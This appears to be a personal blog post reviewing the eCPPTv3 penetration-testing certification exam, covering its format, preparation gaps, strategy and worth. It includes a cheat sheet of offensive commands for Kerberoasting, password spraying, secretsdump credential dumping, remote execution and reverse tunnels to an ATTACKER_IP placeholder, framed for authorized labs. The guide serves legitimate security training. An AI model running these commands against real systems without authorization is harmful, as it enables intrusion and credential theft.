---
title: "eCPPT Deep-Dive: Part 11 - The Exam: Review, Strategy & Verdict"
date: 2026-12-31 09:00:00 +0300
categories: [Cyber Security, Penetration Testing]
tags: [ecppt, ecpptv3, ine, certification, active-directory, exam-review, exam-strategy, penetration-testing, cyber-security, red-team]
description: "The capstone of the eCPPT series: a candid review of the eCPPTv3 exam — format, domain weights, where the course falls short, the tools and commands that matter, common complaints, a timing strategy, and whether the certification is worth it."
image:
  path: /assets/images/posts/ecppt/part-11-cover.png
  alt: "eCPPT Masterclass Part 11 - The Exam: Review, Strategy & Verdict"
series: "eCPPTv3 Certified Professional Penetration Tester"
part: 11
toc: true
schema:
  type: Article
  author: Abdulrahman M. Fathi
---

This is the capstone of our **eCPPT (eLearnSecurity Certified Professional Penetration Tester)** series. The previous ten parts walked through the curriculum — from x86 assembly and buffer overflows to Active Directory, lateral movement, and C2. This final part steps back from the techniques and looks at the **exam itself**: what it is like, where the official course leaves gaps, the tooling that actually matters on the day, and whether the certification is worth your time and money.

I recently passed the **eCPPTv3**. Rather than offer one more isolated opinion, this write-up cross-checks my experience against a range of public candidate reviews, so you get the points everyone agrees on, the ones people disagree on, and a realistic plan.

> This post contains no exam questions, answers, or lab specifics. Prices and rules change frequently, so always confirm the current details with INE before you buy.
{: .prompt-info }

## Key Takeaways

* **Format**: A 24-hour, 45-question, auto-graded practical exam. No written report is required, and results usually arrive within a few hours.
* **Active Directory is the centre of gravity**: AD is the single largest domain at 30%, and combined with Exploitation & Post-Exploitation (25%) it decides most of your score. In practice the lab can feel even more AD-heavy than the weighting suggests.
* **The course alone is often not enough**: The most consistent criticism across reviews is that the official training — especially its Active Directory material — needs supplementing, because AD is taught largely from a Windows box while the exam hands you Kali.
* **Know your toolkit cold**: The exam machine is a stock, internet-less Kali. You cannot install anything, so fluency with the pre-installed tools (nmap, netexec/crackmapexec, the Impacket suite, BloodHound, hashcat) matters more than raw knowledge.
* **Expect password attacks and plan your time**: Credential guessing and hash cracking feature heavily. Work wordlists from small to large, timebox each attempt, and treat fatigue as a real adversary over 24 hours.

---

## The Exam at a Glance

| Item | Details |
|------|---------|
| **Duration** | 24 hours |
| **Questions** | 45, mostly multiple choice, plus some flags |
| **Passing score** | At least 70% overall |
| **Environment** | Browser-based Kali machine, no internet access |
| **Report** | Not required |
| **Results** | Usually within a few hours (auto-graded) |
| **Voucher** | Expires 180 days after purchase |
| **Retake** | One free retake, to be completed within 14 days |
| **Validity** | Three years |

As of December 2026, [one pricing guide](https://cursosdeciberseguridad.com/en/ecppt-ine-certification-review/) listed the voucher at around $450, or $599 bundled with three months of training. INE runs regular sales, so it can pay to wait for one.

### Official Domain Weights

| Domain | Weight |
|--------|--------|
| Active Directory Penetration Testing | 30% |
| Exploitation & Post-Exploitation | 25% |
| Initial Access | 15% |
| Web Application Penetration Testing | 15% |
| Information Gathering & Reconnaissance | 10% |
| Exploit Development | 5% |

*Source: [INE Security — official eCPPT page](https://ine.com/security/certifications/ecppt-certification)*

On paper, Active Directory is 30%. In practice it can feel like more: [one reviewer](https://blog-3tn.pages.dev/en/posts/ine-ecpptv3-review/) estimated it at close to 80% of their exam.

---

## v2 and v3 Are Different Exams

Version 3 arrived in June 2024, and the change from v2 was dramatic. The older exam gave you seven days of testing plus seven more for a written report, and leaned heavily on **pivoting** and **buffer overflows**. Version 3 is a single **24-hour, auto-graded** exam centred on **Active Directory**, with no report at all.

The practical consequence: much of the eCPPT material online describes v2. Always check the date and version of any review or set of notes before you build a study plan around it.

---

## The Course: What Works and What Doesn't

**What works.** The instruction is clear, and the Active Directory section starts from the fundamentals. If AD is new to you, it is a solid first exposure to the concepts.

**What doesn't.** Nearly every review echoes the same point: the course is not sufficient on its own. The recurring reason is that AD is taught mostly through an RDP session to a Windows machine using tools like PowerView, while the exam drops you onto Kali and expects you to work with the Impacket suite and netexec. You have to close that gap yourself.

The resources candidates recommend most often:

* **HTB Academy** — *Introduction to Active Directory*, then *Active Directory Enumeration & Attacks*
* **Hack The Box** — the *Active Directory 101* track (easy and medium boxes)
* **TryHackMe** — the *Jr Penetration Tester* path for general foundations
* **GOAD (Game of Active Directory)** — a free, self-hosted AD lab for practising from Kali

If time is short, some reviewers postpone buffer overflows and C2. Remember that exploit development is still an official 5% domain, so that is a deliberate trade-off, not a free skip.

---

## Tools to Be Comfortable With

Because the exam machine is a stock Kali with no internet and no way to install anything, the real preparation is making these second nature **before** you sit down. None of this is exam-specific — it is the standard toolkit for any internal-network assessment.

| Stage | Tools |
|-------|-------|
| Recon & scanning | `nmap`, `fping`, `netexec` / `crackmapexec` |
| Web | `whatweb`, `gobuster` / `ffuf`, `wpscan`, Burp Suite |
| SMB / RPC / LDAP | `smbclient`, `rpcclient`, `ldapsearch`, `enum4linux-ng` |
| AD enumeration | `kerbrute`, BloodHound (`bloodhound-python`), `netexec`, PowerView |
| AD exploitation | Impacket (`GetNPUsers`, `GetUserSPNs`, `secretsdump`, `psexec`, `wmiexec`), `evil-winrm` |
| Credentials & hashes | `hydra`, `hashcat`, `john` |
| Remote access | `xfreerdp`, `evil-winrm`, `ssh` |
| Privilege escalation | `winPEAS`, `linpeas`, GTFOBins, `searchsploit` |

> `evil-winrm` is the tool reviewers most often report as unreliable on the exam machine. Make sure you know an alternative way in — for example Impacket's `psexec` or `wmiexec` — so a single broken binary never blocks your whole path.
{: .prompt-warning }

---

## Mini Cheat Sheet

A quick reference of common, well-documented commands for the kinds of tasks this exam leans on. Adapt the placeholders (`TARGET`, `USER`, `DOMAIN`, `wordlist`) to your own authorized lab.

**Host discovery and scanning**

```bash
# Sweep a subnet for live hosts
fping -asgq 10.10.10.0/24
nmap -sn 10.10.10.0/24

# Full service enumeration on a host
nmap -p- --min-rate 2000 TARGET          # all ports, fast
nmap -sCV -p 22,80,445,3389 TARGET       # versions + default scripts
```

**SMB / RPC enumeration**

```bash
netexec smb TARGET -u '' -p ''           # null session check
smbclient -L //TARGET/ -N                # list shares
rpcclient -U '' -N TARGET                # then, e.g.: enumdomusers
```

**Web enumeration**

```bash
whatweb http://TARGET
gobuster dir -u http://TARGET -w /usr/share/wordlists/dirb/common.txt
wpscan --url http://TARGET --enumerate u,vp
```

**Active Directory enumeration**

```bash
# Validate a user list against the KDC
kerbrute userenum -d DOMAIN --dc DC_IP users.txt

# Collect data for BloodHound
bloodhound-python -d DOMAIN -u USER -p PASS -ns DC_IP -c All

# Enumerate with valid credentials
netexec smb DC_IP -u USER -p PASS --users --groups --shares
```

**Kerberos: AS-REP roasting and Kerberoasting**

```bash
# Accounts that do not require pre-authentication
impacket-GetNPUsers DOMAIN/ -usersfile users.txt -no-pass -dc-ip DC_IP

# Request service tickets for accounts with SPNs
impacket-GetUserSPNs DOMAIN/USER:PASS -dc-ip DC_IP -request
```

**Password attacks (authorized targets only)**

```bash
# Service brute force / spraying — start with small, targeted lists
hydra -L users.txt -P small.txt TARGET ssh
netexec smb DC_IP -u users.txt -p passwords.txt

# Crack the hashes you collect
hashcat -m 18200 asrep.hash wordlist      # AS-REP
hashcat -m 13100 kerberoast.hash wordlist # TGS / Kerberoast
john --wordlist=wordlist hashes.txt
```

> On wordlists, the reviews are consistent: work from small, targeted lists up to the large ones, and leave `rockyou.txt` for last. A brute force that runs for a very long time is usually a sign you are on the wrong path — not that you need a bigger list.
{: .prompt-tip }

**Post-exploitation and movement**

```bash
# Dump secrets with valid admin credentials
impacket-secretsdump DOMAIN/USER:PASS@TARGET

# Execute with credentials or a hash
impacket-psexec DOMAIN/USER:PASS@TARGET
evil-winrm -i TARGET -u USER -p PASS

# Local privilege-escalation enumeration
./linpeas.sh            # Linux
.\winPEASx64.exe        # Windows
```

**Pivoting / tunneling (more relevant to the course and general practice than to the v3 exam)**

```bash
# Ligolo-ng — proxy on your attacker box, agent on the compromised host
./proxy -selfcert                           # attacker
./agent -connect ATTACKER_IP:11601          # pivot host

# Chisel reverse SOCKS proxy
./chisel server -p 8000 --reverse           # attacker
./chisel client ATTACKER_IP:8000 R:socks    # pivot host
```

> v3 dropped the heavy pivoting that defined v2, so do not over-invest here for the exam — but it remains a core real-world skill and is covered earlier in this series.
{: .prompt-info }

**Handy `hashcat` modes you will keep reaching for**

| Hash type | Mode |
|-----------|------|
| AS-REP (Kerberos 5 AS-REP etype 23) | `18200` |
| Kerberoast (TGS-REP etype 23) | `13100` |
| NTLM | `1000` |
| NetNTLMv2 | `5600` |
| `/etc/shadow` (sha512crypt) | `1800` |
| WordPress (phpass) | `400` |
| KeePass | `13400` |

This is a starting point, not a script to run top to bottom. The exam — like any real assessment — rewards understanding *why* each step applies far more than pasting commands blindly.

---

## What the Questions Feel Like

I won't reproduce the actual exam questions — that breaks INE's exam terms and only helps people cheat. But I *can* describe the **shape** of them, which is genuinely useful and lines up with the public domain weights. The 45 items are short: a specific value, a count, a name, a version string, or a captured flag. They track a single end-to-end engagement, sliced into checkpoints, roughly in this order:

1. **Recon & mapping.** Infrastructure questions — identify the primary domain controller, count Linux vs Windows hosts, count domain controllers, count hosts running a web server or a given database. These reward one clean, complete sweep of the whole subnet.
2. **Service fingerprinting.** Pin exact versions of exposed software (web server, CMS, frameworks) and name the vulnerability class a service is exposed to.
3. **Initial access.** Identify which account is vulnerable to brute force or password spraying, recover a cleartext credential, or exploit a vulnerable web component for a foothold.
4. **Looting & decoding.** Pull data from a compromised database, decode a flag (base64/hex and the like), recover service or root credentials from config.
5. **Privilege escalation.** Identify and use the local privesc path on a Linux or Windows host to reach root/SYSTEM, then read a flag.
6. **Active Directory & lateral movement — the bulk.** Recover local administrator passwords, reuse credentials found on one host to unlock another, abuse Kerberos, and climb to Domain Admin and finally Enterprise Admin, capturing the final flag on the top domain controller.

The takeaway: it reads like **one continuous assessment**, not 45 independent puzzles. Because the questions for a single host are scattered across the paper, reading all 45 first (strategy point 2 below) genuinely pays off — an answer you cannot reach yet is often unlocked by a later step.

---

## How Long Does It Take?

Candidate timings vary widely, which is itself a useful signal: there is enough time, but not so much that you can afford to stall.

| Reviewer | Reported experience |
|----------|---------------------|
| [Reviewer A](https://blog-3tn.pages.dev/en/posts/ine-ecpptv3-review/) | Passed; finished in about 12 hours |
| [Reviewer B](https://kayra.gitbook.io/hackerkayra/write-ups/certificates/certified-professional-penetration-tester-ecpptv3) | Submitted around hour 15, with some questions unanswered |
| [Reviewer C](https://le0pard.vercel.app/blog/INE-eCPPTv3-Exam-Review-April-2025) | Passed first time; took roughly 21 hours |
| [Reviewer D](https://elnurbda.com/posts/19-ecpptv3/) | Passed on the second attempt |
| [Reviewer E](https://thekarantank.github.io/assets/pdf/eCPPT.html) | Failed the first two attempts, then passed |

The common thread: several people describe exhaustion as a bigger obstacle than the technical work. Plan sleep into your 24 hours.

---

## The Common Complaints

**The lab environment.** Reviewers report lag, disconnections, and slow resets. One reviewer says a flag was missing after a reset. Others had a mostly smooth session, so your experience may vary — but do not count on a flawless environment.

**Tools that misbehave.** You cannot download replacements during the exam, so know more than one way to accomplish each task. A broken `evil-winrm` should not be able to stop you.

**Too much password guessing.** This is the single most repeated criticism. It makes parts of the exam feel more like waiting on a wordlist than testing a skill.

**Limited realism.** Multiple-choice wording can nudge you toward the next step, and the absence of a report means you never practise a skill that real engagements depend on.

---

## Exam-Day Strategy

1. **Read the lab guidelines end to end.** They describe the environment and often contain details you will need later.
2. **Read all 45 questions first.** Questions about the same machine may be scattered far apart; one can hint at another.
3. **Keep structured notes.** Separate hosts, credentials, and open questions — and save everything **off** the exam machine (your own notes app or cloud).
4. **Timebox every idea.** When the clock runs out on an approach, move on and return later with fresh eyes.
5. **Avoid unnecessary resets.** They cost real time and can change the state of the lab.
6. **Plan food, breaks, and sleep** as part of the exam, not as interruptions to it.
7. **Keep the two weeks after the exam free.** The free-retake window is short.

---

## Is It Worth It?

**It makes sense if you:**

* Hold the eJPT (or equivalent knowledge) and want a practical next step
* Want a structured first serious exposure to Active Directory attack paths
* Already have an INE subscription, or can buy during one of INE's sales

**Look elsewhere first if you:**

* Need the strongest recognition from employers — the **OSCP** still leads the market
* Want deeper training and real report-writing practice — many reviewers prefer **HTB CPTS** in the same price range
* Are a complete beginner — start with foundations and the eJPT first

My honest take: the **preparation is worth more than the exam**. The exam has real flaws — the brute forcing, the occasionally shaky lab, the hand-holding question style. But if you treat the certification as a reason to properly learn Active Directory from an attacker's Linux box, you will come out genuinely more capable, which is the point.

---

## Conclusion

The eCPPTv3 is useful but imperfect. It will push you to level up in Active Directory, privilege escalation, and time management — provided you study beyond the course and stay patient with the lab.

If you are preparing for it now, good luck. And if you do not pass the first time, you will be in good company: use the per-section score report, fix the weak domains, and take the free retake. That is the end of this series — thank you for following it through all eleven parts.

---

## References & Further Reading

1. INE Security — [eCPPT Certification (official page)](https://ine.com/security/certifications/ecppt-certification)
2. [eCPPTv3 Review 2026](https://blog-3tn.pages.dev/en/posts/ine-ecpptv3-review/)
3. [INE eCPPTv3 Exam Review (April 2025)](https://le0pard.vercel.app/blog/INE-eCPPTv3-Exam-Review-April-2025)
4. [eCPPTv3 Review (personal blog)](https://elnurbda.com/posts/19-ecpptv3/)
5. [eCPPTv3 notes and review (GitBook)](https://kayra.gitbook.io/hackerkayra/write-ups/certificates/certified-professional-penetration-tester-ecpptv3)
6. [The Good, the Bad, and Lessons Learned](https://thekarantank.github.io/assets/pdf/eCPPT.html)
7. [eCPPT Review (notes site)](https://caesar3.gitbook.io/notes/ecppt-review)
8. [eCPPT Certification Review (pricing)](https://cursosdeciberseguridad.com/en/ecppt-ine-certification-review/)

---

## Proof: My eCPPT Certificate

Everything above is written from first-hand experience and cross-checked against other candidates' public reviews. I passed the eCPPTv3 and was awarded the **Certified Professional Penetration Tester** credential on **December 30, 2026**.

- **Certification ID:** 205623553
- **Awarded by:** INE Security
- **Official verification:** [certs.ine.com/da404eac-aaef-41ba-9cfa-16f4cf15f470](https://certs.ine.com/da404eac-aaef-41ba-9cfa-16f4cf15f470)

> ✅ The link above goes straight to INE's own certificate registry — the authoritative, tamper-proof way to confirm this credential.
{: .prompt-tip }

[![eCPPT certificate — Certified Professional Penetration Tester, INE Security](/assets/images/posts/ecppt/ecppt-certificate.png){: .shadow .rounded-10 }](https://certs.ine.com/da404eac-aaef-41ba-9cfa-16f4cf15f470)
_eCPPT — Certified Professional Penetration Tester (INE Security). Click the certificate to verify it on INE._

---

*Author: Abdulrahman M. Fathi (0x3bdo) • Cyber Security Engineer & Penetration Tester*
